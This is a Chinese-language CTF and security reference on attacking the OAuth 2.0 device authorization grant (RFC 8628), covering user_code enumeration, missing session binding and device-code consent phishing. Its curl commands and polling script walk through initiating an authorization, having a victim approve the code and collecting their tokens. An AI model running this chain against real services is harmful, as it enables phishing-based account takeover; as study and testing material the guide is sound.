---
title: OAuth 2.0 设备授权流程（RFC 8628）攻击面
categories: ["web"]
topics:
  - device_code / user_code / verification_uri 字段语义
  - 轮询状态机与 slow_down 退避
  - user_code 熵、枚举与有效性 oracle
  - user_code 与 client / 会话的绑定缺失
  - consent phishing 与设备码钓鱼
  - 与 PKCE 及 RFC 8252 原生 redirect 的组合
signals:
  - device_code
  - user_code
  - verification_uri
  - authorization_pending
  - slow_down
  - grant-type:device_code
  - consent phishing
load_when: 流量或页面出现 device_code/user_code/verification_uri，或题目涉及"在另一台设备上输入代码"的设备码登录时加载本文
---

# OAuth 2.0 设备授权流程（RFC 8628）攻击面

> **适用版本**: RFC 8628（2019-10 起 Proposed Standard）；安全基线见 RFC 9700
> **最后更新**: 2026-12-04
> **覆盖**: 设备授权端点与字段、轮询状态机、user_code 熵与枚举、绑定缺失、consent phishing、PKCE 与 RFC 8252 原生 redirect、CTF 抓包还原与伪造授权
> **参考**: RFC 8628、RFC 8252、RFC 7636、RFC 6749、RFC 9700

---

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

---

## 识别与 Triage

### 第一信号

- 请求或响应出现 `device_code`、`user_code`、`verification_uri`、`verification_uri_complete` 任一。
- 文案是"在另一台设备上输入代码"，或出现 8 位分组短码（如 `WDJB-MJHT`）。
- 轮询端点回 `400` + `{"error":"authorization_pending"}` 或 `{"error":"slow_down"}`。
- `token` 请求的 `grant_type` 为 `urn:ietf:params:oauth:grant-type:device_code`，且全程无 `redirect_uri`。

### 5 分钟检查清单

```bash
# 1. 找设备授权端点（OIDC 元数据里常直接写着）
curl -sS https://as.target/.well-known/openid-configuration \
  | grep -Eo '"device_authorization_endpoint":"[^"]+"'

# 2. 起一次设备授权，看字段是否齐全
curl -sS -X POST "$DEV_AUTH" -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'client_id=demo-client' --data-urlencode 'scope=openid profile' \
  | tee /tmp/dev.json | jq .

# 3. 拿 device_code 立刻探一次 token（必然 pending）
curl -sS -X POST "$TOKEN_EP" -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'grant_type=urn:ietf:params:oauth:grant-type:device_code' \
  --data-urlencode "device_code=$(jq -r .device_code /tmp/dev.json)" \
  --data-urlencode 'client_id=demo-client' | jq .
```

### 现象→推断

| 现象 | 推断 | 下一步 |
| --- | --- | --- |
| `expires_in` 很长（>600s）且无限速 | 在线枚举窗口大 | 按 20^8 估可行性，小样本测响应差异 |
| 无效码与有效码返回不同状态码/文案 | 存在 user_code 有效性 oracle | 枚举前先算信噪比 |
| `POST /device` 无 Cookie 也回 200 并要确认 | 批准未绑会话 | 用自己会话批准他人 code，看授权落到哪个 client |
| `verification_uri_complete` 进 Referer/日志 | user_code 随 URL 泄漏 | 查跳转链、统计脚本、CDN 日志 |

---

## 核心知识点

### 设备授权端点与响应字段

`POST {device_authorization_endpoint}`，`application/x-www-form-urlencoded`；公开客户端只需 `client_id` 与 `scope`，机密客户端加 `Authorization: Basic`。响应含 `device_code`、`user_code`（如 `WDJB-MJHT`）、`verification_uri`、`expires_in=1800`、`interval=5`。

| 字段 | 含义 | 攻击面 |
| --- | --- | --- |
| `device_code` | 设备持有的长随机串，**等价一次性 bearer** | 泄漏即可换 token，无需 user_code |
| `user_code` | 给人输入的短码，约 20 符号 × 8 位 | 熵低、可枚举、可钓鱼 |
| `verification_uri` | 用户手动访问的页面 | 常被仿冒做 consent phishing |
| `verification_uri_complete` | 预填 user_code 的链接 | 进 Referer/历史/截图即泄漏 |
| `expires_in` | 两码寿命 | 越长枚举窗口越大 |
| `interval` | 最小轮询间隔，缺省 5 | 客户端忽略即吃 `slow_down` |

### 轮询状态机：authorization_pending / slow_down / access_denied / expired_token

请求为 `POST {token_endpoint}`，`grant_type=urn:ietf:params:oauth:grant-type:device_code&device_code=<device_code>&client_id=<client_id>`。失败均为 HTTP 400 + JSON `error`，只有签发成功是 200：

| error | 含义 | 正确动作 |
| --- | --- | --- |
| `authorization_pending` | 用户还没批准 | 保持 `interval` 继续轮询 |
| `slow_down` | 轮询太快 | `interval` **再加 5 秒**，对后续请求生效 |
| `access_denied` | 用户拒绝 | 立即停止，不可重试 |
| `expired_token` | `device_code` 过期 | 停止，重新发起授权 |

`slow_down` 的 +5 是**累加**语义而非"重置为 5"；`device_code` 须哈希存储且一次性消费，同码换到两份 token 属明确缺陷。

### user_code 熵与枚举面

RFC 8628 §6.1：至少 8 字符、字符集约 20 符号（`20^8 ≈ 2.56e10`，≈34.5 bit）；验证端点必须限速并计数封禁；user_code 与 device_code 一一对应且用后失效。枚举的真实威胁不在"猜中直接拿 token"，而在：

1. **有效性 oracle**：无效码回"代码不存在"，有效未批准码回"请确认授权，client X 请求 scope Y"，直接泄漏 client 与 scope。
2. **撞批准**：枚举到他人待批准码并代为批准，后果取决于授权归属。
3. **短码 + 长 `expires_in` + 无限速**：配合分布式 IP 可把 34.5 bit 压进可试范围。

实现常把规范化做错：大小写、连字符、`O/0`、`I/1` 剥离规则不一致会产生等价类，进一步压低有效熵。

### 绑定关系：user_code ↔ device_code ↔ client_id ↔ 会话

RFC 只要求 `user_code` 绑定发起请求的 `client_id` 与对应 `device_code`，**没有**要求绑定"批准者所在的浏览器会话"，因此两个方向都可能错配：

- **正常但危险（consent phishing）**：攻击者用自己的 `client_id` 发起授权拿到 `user_code`，把受害者引到真实 `verification_uri` 输入；受害者一批准，token 直接落到**攻击者的 client**，全程不需交出密码。话术多为"客服/IT 支持/设备配对"，攻击者随后轮询拿 `access_token`/`refresh_token`。
- **反向错配**：若批准时允许提交任意 `client_id`，或用 `user_code` 反查时不校验 client，攻击者可把受害者批准挂到自己控制的 client 上。

防御正解是把批准动作与发起会话绑定，并在同意页明示 `client_name` 与 `scope`。CTF 等价形态：给 pcap/HAR/代理日志，要求还原 token 或伪造一次设备授权。

### 与 PKCE 及 RFC 8252 原生 redirect 的组合

- **PKCE（RFC 7636）可叠加**：授权请求带 `code_challenge` + `method=S256`，token 请求带 `code_verifier`，可防 `device_code` 被截获后直接复用；很多实现支持但不校验。
- **RFC 8252 原生 App**：redirect 用 loopback（`http://127.0.0.1:{端口}/callback`）或 reverse-DNS scheme（`com.example.app:/oauth`），不鼓励 `urn:`；设备流是为"无浏览器/受限输入"设备准备的替代方案。
- **混用缺陷**：token 端点 `grant_type` 校验不严，允许把 `device_code` 当 `code` 提交，或忽略设备流里的 `redirect_uri`。

---

## 攻击链与解题流程

### Step 1：从流量中定位设备授权交换

**前提**：手上有 pcap/HAR/日志，或能对目标发请求。

```bash
# pcap：找 form-urlencoded 的设备授权请求与响应；HAR 可用 jq 直接 select("device_code")
tshark -r cap.pcap -Y 'http.request.method=="POST"' \
  -T fields -e http.request.uri -e http.file_data | grep -i 'client_id'
```

**失败分支**：HTTPS 无密钥 —— 先找 `SSLKEYLOGFILE` 或用 `tls.app_data` 配已知明文；否则转 Step 3 自己发一轮。

### Step 2：提取 device_code 并重放轮询

**前提**：拿到 `device_code`、`client_id` 与 token 端点，码未过期且未被消费。

```bash
curl -sS -X POST "$TOKEN_EP" -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'grant_type=urn:ietf:params:oauth:grant-type:device_code' \
  --data-urlencode "device_code=$DEVICE_CODE" --data-urlencode "client_id=$CLIENT_ID" | jq .
# authorization_pending → 还没批准；200 + access_token → 直接成功
```

**失败分支**：`expired_token` 说明码已死需重发；刚拿的码却回 `invalid_grant`，多为 `client_id` 不匹配或已被消费。

### Step 3：自己发起一次设备授权拿 user_code

**前提**：知道 `client_id`（前端 JS、App 反编译、公开注册端点）；公开客户端无需 secret。

```bash
curl -sS -X POST "$DEV_AUTH" -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "client_id=$CLIENT_ID" --data-urlencode 'scope=openid profile email' \
  | tee /tmp/dev.json | jq .
echo "让受害者在 $(jq -r .verification_uri /tmp/dev.json) 输入 $(jq -r .user_code /tmp/dev.json)"
```

**失败分支**：`invalid_client` 是机密客户端，需 Basic 或 mTLS；`invalid_scope` 说明有 scope 白名单，退回最小 scope。

### Step 4：完成验证并换取 token

**前提**：能操作受害者会话（社工点击，或题目给了已登录 Cookie），`user_code` 未过期。

```bash
# 模拟受害者在真实域名提交 user_code 并同意
curl -sS -c /tmp/cj -b /tmp/cj -X POST "$(jq -r .verification_uri /tmp/dev.json)" \
  --data-urlencode "user_code=$(jq -r .user_code /tmp/dev.json)" \
  --data-urlencode 'action=approve' -L -o /dev/null -w '%{http_code} %{url_effective}\n'
# 攻击者侧轮询拿 token
curl -sS -X POST "$TOKEN_EP" -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'grant_type=urn:ietf:params:oauth:grant-type:device_code' \
  --data-urlencode "device_code=$(jq -r .device_code /tmp/dev.json)" \
  --data-urlencode "client_id=$CLIENT_ID" | tee /tmp/tok.json | jq .
```

**失败分支**：批准后仍 `authorization_pending` —— 同意页可能有二次确认（`action=allow`）或 CSRF token；先 `GET $VERIFY` 抓字段名再重放。

### Step 5：校验 token 与 scope

**前提**：已拿到 `access_token`。

```bash
TOKEN=$(jq -r .access_token /tmp/tok.json)
curl -sS -H "Authorization: Bearer $TOKEN" https://api.target/userinfo | jq .
jq -r '.scope' /tmp/tok.json    # 对比申请与实际签发 scope
```

**失败分支**：有值却 `invalid_token` —— 查 `token_type` 大小写与 `audience`；也可能是 token 绑了 IP/设备指纹。

---

## 常见变体与绕过

- **`slow_down` 不累加**：服务端只"这次拒绝、数值不涨"，可高频打满；反向也有把 `interval` 设成 1 秒的。
- **`device_code` 可重放**：同一码换到两份 token，绕开一次性消费。
- **user_code 归一化缺陷**：`wdjb-mjht`、`WDJBMJHT`、`WDJB_MJHT` 全接受，等价类扩大甚至碰撞。
- **`verification_uri_complete` 无会话校验**：链接本身即可完成批准，等于把 user_code 降级成 URL 里的 bearer。
- **机密客户端允许无认证轮询**：有 `device_code` 就能换 token，`client_id` 校验形同虚设。

---

## 工具与脚本模板

```bash
#!/usr/bin/env bash
# device-poll.sh: 按 RFC 8628 退避轮询 token 端点
# usage: ./device-poll.sh <token_endpoint> <client_id> <device_code>
set -u
TOKEN_EP="${1:?token endpoint}"; CLIENT_ID="${2:?client id}"; DEVICE_CODE="${3:?device code}"
interval=5
while :; do
  body=$(curl -sS -X POST "$TOKEN_EP" -H 'Content-Type: application/x-www-form-urlencoded' \
    --data-urlencode 'grant_type=urn:ietf:params:oauth:grant-type:device_code' \
    --data-urlencode "device_code=$DEVICE_CODE" \
    --data-urlencode "client_id=$CLIENT_ID" -w '\n%{http_code}')
  code=$(printf '%s' "$body" | tail -n1); json=$(printf '%s' "$body" | sed '$d')
  err=$(printf '%s' "$json" | jq -r '.error // empty' 2>/dev/null)
  case "$err" in
    "")                    echo "[+] token: $json"; break ;;
    authorization_pending) echo "[.] pending, sleep ${interval}s" ;;
    slow_down)             interval=$((interval + 5)); echo "[!] slow_down -> ${interval}s" ;;
    access_denied)         echo "[-] 用户拒绝"; break ;;
    expired_token)         echo "[-] device_code 过期"; break ;;
    *)                     echo "[-] 未知错误 $err (http $code): $json"; break ;;
  esac
  sleep "$interval"
done
```

---

## 易错点与验证

| 现象 | 原因 | 验证方法 |
| --- | --- | --- |
| 一直 `authorization_pending` 但用户说已同意 | 同意落到另一个 `client_id`，或同意页没真正 approve | 抓同意页最终 POST，比对 `client_id`/`user_code` |
| 收到 `slow_down` 后按 5 秒轮询仍报 `slow_down` | 应累加 +5，实现丢了上次 `interval` | 打时间戳，看是否仍小于要求间隔 |
| 枚举 user_code 无结果也不报错 | 验证端点对无效码返回同一页面（防 oracle） | 对比"提交前 GET"与"提交后 POST"的差异 |
| PKCE 参数带了却没起作用 | 服务端未校验 `code_verifier` | 故意用错误 verifier 换 token，仍成功即未校验 |

---

## 进阶方向

- 精读 RFC 9700 关于设备流与公共客户端的建议，理解为何应并用 PKCE。
- 对比各语言 OAuth 库对 `slow_down` 的退避（多数把 +5 写成固定 5）。

## 参考来源

- [RFC 8628: OAuth 2.0 Device Authorization Grant](https://datatracker.ietf.org/doc/html/rfc8628)（访问于 2026-12-04）
- [RFC 8252: OAuth 2.0 for Native Apps](https://datatracker.ietf.org/doc/html/rfc8252)（访问于 2026-12-04）
- [RFC 7636: Proof Key for Code Exchange (PKCE)](https://datatracker.ietf.org/doc/html/rfc7636)（访问于 2026-12-04）
- [RFC 6749: The OAuth 2.0 Authorization Framework](https://www.rfc-editor.org/rfc/rfc6749.html)（访问于 2026-12-04）
- [RFC 9700: Best Current Practice for OAuth 2.0 Security](https://datatracker.ietf.org/doc/html/rfc9700)（访问于 2026-12-04）
- [OAuth 2.0 authentication vulnerabilities - PortSwigger](https://portswigger.net/web-security/oauth)（访问于 2026-12-04）
